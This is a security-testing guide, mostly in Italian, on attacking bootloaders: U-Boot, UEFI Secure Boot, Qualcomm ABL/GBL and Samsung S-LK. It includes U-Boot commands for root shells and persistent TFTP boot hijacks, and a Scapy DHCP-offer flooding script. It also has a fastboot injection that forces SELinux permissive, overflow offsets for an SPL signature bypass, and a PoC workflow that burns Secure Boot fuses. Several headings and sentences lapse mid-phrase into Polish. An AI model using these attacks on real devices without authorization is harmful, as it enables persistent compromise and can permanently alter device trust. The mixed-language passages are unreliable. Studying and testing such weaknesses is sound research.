# <span class="translation-source-anchor" id="bootloader-testing"></span>Test del bootloader

{{#include ../../banners/hacktricks-training.md}}

I seguenti passaggi sono consigliati per modificare le configurazioni di avvio del dispositivo e testare bootloader come U-Boot e quelli di classe UEFI. Concentrati sull’ottenere l’esecuzione del codice nelle fasi iniziali, sulla valutazione delle protezioni contro firme non valide e rollback e sull’abuso dei percorsi di ripristino o avvio dalla rete.

Correlato: aggiramento del secure boot MediaTek tramite patch di bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="soluzioni-rapide-per-u-boot-e-abuso-dellambiente"></span><span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Interventi rapidi su U-Boot e abuso dell’ambiente

1. Accedi alla shell dell’interprete
   - Durante l’avvio, premi un tasto di interruzione noto (spesso un tasto qualsiasi, 0, spazio o una sequenza “magica” specifica della scheda) prima che venga eseguito `bootcmd` per accedere al prompt di U-Boot.<sup>[[1]](#references)</sup>

2. Esamina lo stato di avvio e le variabili
   - Comandi utili:
     - `printenv` (scarica l’ambiente)
     - `bdinfo` (informazioni sulla scheda, indirizzi di memoria)
     - `help bootm; help booti; help bootz` (metodi di avvio del kernel supportati)
     - `help ext4load; help fatload; help tftpboot` (caricatori disponibili)

3. Modifica gli argomenti di avvio per ottenere una shell root
   - Aggiungi `init=/bin/sh` affinché il kernel apra una shell invece di avviare il normale processo init:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Avvia dalla rete tramite il tuo server TFTP
   - Configura la rete e recupera un’immagine kernel/FIT dalla LAN:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Rendi permanenti le modifiche tramite l’ambiente
   - Se la memoria dell’ambiente non è protetta dalla scrittura, puoi rendere persistente il controllo:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Verifica la presenza di variabili come `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` che influenzano i percorsi di fallback. Valori configurati in modo errato possono consentire di accedere ripetutamente alla shell.

6. Verifica le funzionalità di debug/non sicure
   - Cerca: `bootdelay` > 0, `autoboot` disabilitato, `usb start; fatload usb 0:1 ...` senza restrizioni, possibilità di eseguire `loady`/`loads` tramite seriale, `env import` da supporti non attendibili e kernel/ramdisk caricati senza verifiche della firma.

7. Test delle immagini/verifiche di U-Boot
   - Se la piattaforma dichiara di supportare l’avvio sicuro/verificato con immagini FIT, prova sia immagini non firmate sia immagini manomesse:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - L’assenza di `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` o il comportamento legacy `verify=n` spesso consentono di avviare payload arbitrari.
   - Non fermarti a un semplice risultato di consentito/negato: recenti ricerche su FIT hanno mostrato che il percorso di verifica stesso può costituire una superficie d’attacco prima dell’autenticazione. Esegui test negativi sui dati FIT archiviati esternamente (`data-offset`, `data-position`, `data-size`), sulla selezione della configurazione firmata, su `loadables` e sulla gestione di overlay / `extra-conf`.
   - Se hai un albero dei sorgenti corrispondente, `test/vboot/vboot_test.sh` è un modo rapido per riprodurre il comportamento di verifica FIT nella sandbox di U-Boot prima di intervenire sull’hardware reale.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` e i flussi di avvio tramite script
   - Nelle build moderne di U-Boot, spesso `bootcmd` è solo un wrapper intorno a Standard Boot. Ciò significa che i supporti scrivibili, PXE o la memoria flash SPI possono diventare il vero confine di fiducia, anche quando l’ambiente visibile sembra innocuo.
   - Il bootmeth `extlinux` cerca `extlinux/extlinux.conf` in `/` e `/boot`; il bootmeth per gli script cerca prima `boot.scr.uimg` e poi `boot.scr`. Nell’avvio di rete, il nome del file di script può provenire da `boot_script_dhcp`.
   - Comandi utili per il triage:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Casi d’abuso da testare: supporti USB/SD controllati da un attaccante che precedono gli altri in `boot_targets`, `/boot/extlinux/extlinux.conf` scrivibile, un server TFTP malevolo che fornisce `boot.scr` oppure l’esecuzione di script da SPI tramite `script_offset_f`.
   - Se la piattaforma si affida alla verifica FIT, assicurati che le configurazioni siano firmate a livello di configurazione e non solo per singola immagine; `required-mode=all` è più rigoroso che accettare una qualsiasi singola chiave obbligatoria.

### <span class="translation-source-anchor" id="dati-fit-esterni-di-spl-copiati-prima-della-verifica"></span><span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Dati FIT esterni copiati da SPL prima della verifica

Per il caricamento FIT da SPL, una firma di configurazione integra non rende sicuri i metadati dei payload esterni. U-Boot esclude `data-position`, `data-offset` e `data-size` dalle proprietà di configurazione firmate. Nei percorsi interessati di `load_simple_fit()`, SPL ricava da questi campi un offset di origine e la lunghezza della copia, quindi chiama `info->read()` **prima** di verificare l’hash dell’immagine. Un FIT appositamente costruito su un supporto di avvio scrivibile può quindi sovrascrivere la RAM senza falsificare una firma. La proprietà firmata `load` normalmente fissa la destinazione: determina quindi innanzitutto se una copia troppo grande può raggiungere lo stack o altri dati di controllo partendo da quell’indirizzo.<sup>[[15]](#references)[[16]](#references)</sup>

Traccia il caricatore effettivo della scheda e la mappa di memoria, invece di presumere una lettura da flash: il caricatore RAM dimostrato ha raggiunto `spl_ram_load_read()` e `memcpy()`. Nel punto della chiamata, registra `fit_offset` e qualsiasi indirizzo di base FIT aggiunto dal lettore, la lunghezza del blocco del caricatore (`spl_get_bl_len(info)`), l’eventuale allineamento specifico del fork, il conseguente `read_offset` e la `size` del trasferimento, la destinazione `src_ptr` e la posizione dell’indirizzo di ritorno salvato. Verifica se una regione sorgente mappata e contigua copre la distanza di copia richiesta, se si sovrappone alla destinazione e se i byte nella posizione sorgente possono fornire un puntatore ai dati FIT controllati dall’attaccante. La [tecnica generica di sovrascrittura parziale dell’indirizzo di ritorno](../../binary-exploitation/stack-overflow/ret2win/) si applica se un puntatore completo non può soddisfare i vincoli di allineamento del caricatore.<sup>[[16]](#references)</sup>

Nella build di test a 32 bit per AST2600 dei ricercatori, `src_ptr` era `0x80001000` e l’indirizzo di ritorno salvato da `memcpy` si trovava a `0x902ffe24`. Hanno usato una build upstream modificata con gli helper di OpenBMC per il posizionamento e l’allineamento dello stack: il lettore RAM aggiungeva una base FIT di `0x10000` e quegli helper arrotondavano l’offset sorgente per difetto a un multiplo di `ARCH_DMA_MINALIGN` (64 byte). Un utile puntatore little-endian all’indirizzo `0x902fffe4` e una copia che terminava un byte prima hanno modificato soltanto i tre byte meno significativi dell’indirizzo di ritorno salvato, preservandone il byte alto, noto come zero. Il caricatore RAM upstream usa invece una lunghezza del blocco di un byte, quindi questo allineamento a 64 byte e la tecnica di sovrascrittura parziale non sono requisiti generali di SPL. Ricalcola gli indirizzi, la lunghezza del blocco del caricatore e l’estensione della copia per ogni build. Nel calcolo originale riportato di seguito, `fit_offset` indica l’aggiunta effettiva della base FIT da parte del lettore RAM, non necessariamente l’argomento passato a `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Poprawka w upstreamie ogranicza zarówno surowy rozmiar `data-size`, jak i **wyrównany do bloku** rozmiar transferu przed `info->read()`. Il suo percorso di sovrapposizione supera la capacità effettiva del buffer, mentre gli altri chiamanti usano `CONFIG_SYS_BOOTM_LEN`, che è solo un limite massimo indicativo e non dimostra che la destinazione disponga di altrettanta memoria libera. Nel valutare un fork del fornitore, verifica che questi controlli siano presenti e confronta l'intervallo di copia consentito con lo stack SPL effettivo della scheda e le aree riservate.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="superficie-di-attacco-del-network-boot-dhcppxe-e-server-malevoli"></span><span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Powierzchnia ataku związana z rozruchem sieciowym (DHCP/PXE) i nieuczciwymi serwerami

9. Fuzzing parametrów PXE/DHCP
   - Obsługa starszego BOOTP/DHCP w U-Boot miała problemy z bezpieczeństwem pamięci. Ad esempio, CVE‑2024‑42040 descrive la divulgazione di memoria tramite risposte DHCP appositamente costruite, che possono esporre in rete byte della memoria di U-Boot.<sup>[[4]](#references)</sup> Mettete alla prova i percorsi del codice DHCP/PXE con valori eccessivamente lunghi o limite (nome del file di avvio dell’opzione 67, opcje dostawcy, pola file/servername), i obserwuj, czy występują zawieszenia lub wycieki.
   - Minimalny fragment kodu Scapy do testowania parametrów rozruchu podczas rozruchu sieciowego:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Verifica inoltre se i campi del nome file PXE vengono passati alla logica della shell/del loader senza essere sanificati quando vengono concatenati a script di provisioning lato sistema operativo.

10. Testowanie wstrzykiwania poleceń przez nieuczciwy serwer DHCP
   - Configura un servizio DHCP/PXE non autorizzato e prova a inserire caratteri nei campi del nome file o delle opzioni per raggiungere gli interpreti di comandi nelle fasi successive della catena di avvio. L’ausiliario DHCP di Metasploit, `dnsmasq` o script Scapy personalizzati sono efficaci. Assicurati prima di isolare la rete del laboratorio.

## <span class="translation-source-anchor" id="modalità-di-recovery-della-rom-del-soc-che-sovrascrivono-il-boot-normale"></span><span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Tryby odzyskiwania ROM-u SoC, które zastępują normalny rozruch

Molti SoC dispongono di una modalità «loader» della BootROM che accetta codice tramite USB/UART anche quando le immagini flash non sono valide. Se i fusibili del secure boot non sono stati bruciati, ciò può consentire l’esecuzione di codice arbitrario in una fase molto precoce della catena di avvio.

- NXP i.MX (tryb pobierania szeregowego)
  - Narzędzia: `uuu` (mfgtools3) lub `imx-usb-loader`.
  - Przykład: `imx-usb-loader u-boot.imx` — przesłanie i uruchomienie własnego U-Boot z pamięci RAM.
- Allwinner (FEL)
  - Narzędzie: `sunxi-fel`.
  - Przykład: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` lub `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Narzędzie: `rkdeveloptool`.
  - Przykład: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` — załadowanie loadera, a następnie przesłanie własnego U-Boot.

Verifica se i fuse eFuse/OTP del secure boot del dispositivo sono stati programmati. In caso contrario, le modalità di download della BootROM spesso aggirano qualsiasi verifica di livello superiore (U-Boot, kernel, rootfs), eseguendo direttamente il payload di primo stadio dalla SRAM/DRAM.

## <span class="translation-source-anchor" id="bootloader-uefidi-classe-pc-verifiche-rapide"></span><span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Bootloader di classe UEFI/PC: controlli rapidi

11. Manomissione dell’ESP, rollback e test di registrazione delle chiavi
   - Monta la EFI System Partition (ESP) e verifica la presenza dei componenti del loader: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, percorsi dei loghi dei produttori.
   - Se possibile, estrai dal sistema operativo lo stato di Secure Boot e i database delle chiavi:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Se la piattaforma è in Setup Mode, accetta la registrazione di chiavi non autenticate o viene fornita con una Platform Key (PK) di test/predefinita (classe PKfail), un amministratore locale o un aggressore con accesso fisico può registrare una propria KEK/db e mantenere Secure Boot apparentemente «abilitato» pur avviando binari EFI arbitrari.<sup>[[3]](#references)</sup>
   - Prova ad avviare componenti di boot con firma valida, ma vulnerabili o di versione precedente, se le revoche di Secure Boot (dbx) non sono aggiornate. Se la piattaforma considera ancora attendibili vecchi shim/boot manager, spesso è possibile caricare il proprio kernel o `grub.cfg` dall’ESP per ottenere persistenza.
   - Su Windows, gli host aggiornati possono comunque accettare boot manager vulnerabili con firma valida se il firmatario `Microsoft Windows Production PCA 2011` è ancora assente da `dbx` nel firmware, come osservato con BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Un bypass in stile Baton Drop può registrare un MOK dell’aggressore; uno shim legittimo può quindi caricare, negli avvii successivi, un payload EFI firmato con quella chiave.<sup>[[12]](#references)[[13]](#references)</sup> La revoca successiva del vecchio firmatario Windows non rimuove il MOK registrato, perciò il percorso basato sullo shim può persistere se lo shim continua a essere considerato attendibile.<sup>[[12]](#references)</sup>
   - Prima di testare questo percorso di rollback su una macchina UEFI autorizzata, verifica lo **stato effettivo delle revoche nel firmware**, non solo la cronologia degli aggiornamenti di Windows.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft fornisce questo controllo di sola lettura in PowerShell con privilegi elevati per il firmatario del 2011 in `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` è solo un indizio: verifica lo specifico componente di boot con firma valida e le altre revoche in un ambiente di laboratorio ripristinabile.<sup>[[12]](#references)[[14]](#references)</sup> Un aggiornamento del registro in attesa o un certificato di firma scaduto non equivalgono a una revoca `dbx` completata.<sup>[[13]](#references)[[14]](#references)</sup>

12. Test di revoca di shim obsoleti / SBAT / dbx
   - Gli shim obsoleti firmati da Microsoft e le varianti dei produttori possono ancora offrire un percorso di bootkit in stile BYOVD se le revoche non sono aggiornate. In un laboratorio isolato, inserisci nell’ESP uno shim storicamente vulnerabile e prova a concatenare l’avvio del tuo `grubx64.efi` o kernel.<sup>[[11]](#references)</sup>
   - Triage rapido:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Se lo shim continua a essere eseguito nonostante sia presente nell’elenco di revoca, il firmware/sistema operativo ha aggiornamenti `dbx` obsoleti oppure considera attendibile un loader derivato che non ha mai ereditato le protezioni SBAT upstream.

13. Bug nell’analisi dei loghi di avvio (classe LogoFAIL)
   - Diversi firmware OEM/IBV erano vulnerabili a difetti nell’analisi delle immagini in DXE, che elabora i loghi di avvio. Se un aggressore può collocare un’immagine appositamente realizzata sull’ESP in un percorso specifico del produttore (ad es., `\EFI\<vendor>\logo\*.bmp`) e riavviare il sistema, potrebbe essere possibile eseguire codice nelle prime fasi dell’avvio anche con Secure Boot abilitato. Verifica se la piattaforma accetta loghi forniti dall’utente e se è possibile scrivere in quei percorsi dal sistema operativo.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="lacune-di-attendibilità-di-androidqualcomm-abl--gbl-android-16"></span><span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Lacune di fiducia in Android/Qualcomm ABL + GBL (Android 16)

Nei dispositivi Android 16 che usano ABL di Qualcomm per caricare la **Generic Bootloader Library (GBL)**, verifica se ABL **autentica** l’app UEFI caricata dalla partizione `efisp`. Se ABL verifica solo la **presenza** di un’app UEFI e non ne controlla le firme, una primitiva di scrittura su `efisp` consente l’**esecuzione di codice non firmato prima dell’avvio del sistema operativo** .<sup>[[6]](#references)[[7]](#references)</sup>

Controlli pratici e percorsi di abuso:

- **primitiva di scrittura efisp**: serve un modo per scrivere un'app UEFI personalizzata in `efisp` (servizio root/privilegiato, bug in un'app OEM, percorso di ripristino/fastboot). Senza questo, la lacuna nel caricamento di GBL non è direttamente raggiungibile.<sup>[[6]](#references)</sup>
- **iniezione di argomenti fastboot OEM** (bug ABL): alcune build accettano token aggiuntivi in `fastboot oem set-gpu-preemption` e li aggiungono alla riga di comando del kernel. Questo può essere usato per forzare SELinux in modalità permissiva, consentendo scritture nelle partizioni protette:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Se il dispositivo è aggiornato con la patch, il comando dovrebbe rifiutare gli argomenti aggiuntivi.<sup>[[5]](#references)[[6]](#references)</sup>
- **Sblocco del bootloader tramite flag persistenti**: un payload in fase di avvio può modificare i flag di sblocco persistenti (ad es. `is_unlocked=1`, `is_unlocked_critical=1`) per simulare `fastboot oem unlock` senza i controlli di approvazione e del server OEM. Si tratta di una modifica durevole dello stato che si applica dopo il riavvio successivo.<sup>[[6]](#references)</sup>

Note difensive/di triage:

- Verificare se ABL esegue la verifica della firma sul payload GBL/UEFI proveniente da `efisp`. In caso contrario, considerare `efisp` una superficie di persistenza ad alto rischio.
- Verificare se i gestori fastboot OEM di ABL sono stati corretti per **convalidare il numero di argomenti** e rifiutare i token aggiuntivi.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Sovrascrittura della callback di download compresso di Samsung S-LK e fusione di KEY2

La PoC S-LK implementa questo percorso USB locale per Exynos `s5e8825` e `s5e9925`; il solo nome del modello non basta a stabilire la compatibilità.<sup>[[17]](#references)</sup> Prepara un loader tramite il protocollo di download Odin, fa avanzare l'output del download compresso finché la callback di risposta USB non è raggiungibile, quindi sostituisce tale callback con un puntatore al codice predisposto.<sup>[[19]](#references)</sup> Il suo resolver ricava la callback, la disposizione del buffer, le routine di I/O a blocchi e la mappatura eseguibile dall'immagine LK fornita e rifiuta le disposizioni inattese, ma non può confermare che il dispositivo esegua quella stessa immagine.<sup>[[18]](#references)</sup> A differenza di un percorso di download BootROM con i fuse non programmati, questo approccio ottiene prima l'esecuzione di codice all'interno del bootloader in esecuzione, quindi modifica il relativo stato di attendibilità.<sup>[[19]](#references)[[21]](#references)</sup>

Usare un archivio del bootloader stock corrispondente e il PIT del dispositivo, insieme al materiale di firma previsto da `sign_bl.py`.<sup>[[20]](#references)</sup> Il firmatario verifica l'identità del prodotto BL/PIT e le dimensioni delle partizioni prima di scrivere gli output rifirmati.<sup>[[20]](#references)</sup> Compilare con Cargo il rifirmatario Android in Rust del repository prima di usare il flusso di firma.<sup>[[17]](#references)</sup> Lo script di compilazione richiama il resolver degli offset e prepara il pacchetto del bootloader e del PIT per il loader; non riutilizzare offset o pacchetti di un'altra build.<sup>[[22]](#references)</sup> Con accesso libusb al telefono in modalità Odin, il flusso di lavoro documentato è:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Il loader convalida il pacchetto e le mappature PIT, chiama il servizio OTP per scrivere e attivare Secure Boot KEY2, quindi esegue il flashing delle immagini del bootloader e del PIT tramite le routine di I/O a blocchi LK, verificando gli hash dei dati riletti.<sup>[[21]](#references)</sup> **L'operazione di fusione precede il flashing**: un errore di flashing successivo può lasciare modificato lo stato di attendibilità senza un set completo di immagini corrispondenti.<sup>[[21]](#references)</sup> Considerare questa operazione della catena di avvio sensibile dal punto di vista del ripristino, non uno sblocco generico per altre piattaforme Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Avvertenza sull'hardware

Prestare attenzione quando si interagisce con la memoria flash SPI/NAND durante le prime fasi di avvio (ad es. mettendo a massa i pin per aggirare le letture) e consultare sempre la scheda tecnica della memoria flash. Cortocircuiti eseguiti al momento sbagliato possono danneggiare il dispositivo o il programmatore.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Note e suggerimenti aggiuntivi

- Provare `env export -t ${loadaddr}` e `env import -t ${loadaddr}` per spostare i blocchi dell'ambiente tra RAM e memoria; alcune piattaforme consentono di importare l'ambiente da supporti rimovibili senza autenticazione.
- Per ottenere la persistenza sui sistemi basati su Linux che si avviano tramite `extlinux.conf`, spesso è sufficiente modificare la riga `APPEND` (inserendo `init=/bin/sh` o `rd.break`) nella partizione di avvio, quando non vengono applicati controlli della firma.
- Se il target usa aggiornamenti dual-slot / A/B, consulta le tecniche anti-rollback e di desincronizzazione degli slot nella [panoramica sull’analisi del firmware](README.md), per non trascurare le lacune di fiducia presenti solo nell’updater, al di fuori del bootloader stesso.
- Se lo userland include `fw_printenv/fw_setenv`, verifica che `/etc/fw_env.config` corrisponda alla posizione effettiva dello storage delle variabili d’ambiente. Offset configurati in modo errato permettono di leggere o scrivere nella regione MTD sbagliata.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Metodologia di test della sicurezza del firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Alla scoperta di LogoFAIL: i pericoli dell’analisi delle immagini durante l’avvio del sistema](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: le chiavi della piattaforma non attendibili compromettono Secure Boot nell’ecosistema UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Dettagli su CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preempted: sbloccare Xiaomi tramite due stringhe non sanificate](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [L’exploit di Qualcomm Snapdragon 8 Elite GBL permette agli aggressori di sbloccare i bootloader](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Architettura del Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: correggere la propagazione di input non attendibile nella riga di comando del kernel](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: aggiungere un controllo per il comando set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Non adatto all’avvio: come aggirare la verifica della firma FIT di U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Nota sulla vulnerabilità VU#616257 - Bootloader shim UEFI firmati da Microsoft vulnerabili all’elusione di Secure Boot](https://kb.cert.org/vuls/id/616257)
- [12] [Bootkit UEFI BlackLotus: il mito è confermato](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: un bootkit UEFI simile a BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Come gestire le revoche di Windows Boot Manager per le modifiche a Secure Boot](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Patch di U-Boot: limitare le dimensioni dei dati esterni prima di leggerli](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Vantaggi nascosti: aggirare la verifica della firma in U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: caricamento di codice non firmato per S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Resolver degli offset della piattaforma S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Loader Odin e driver dei fusibili di S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Flusso di firma del bootloader e del PIT di S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Payload del loader S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Script di compilazione del loader S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
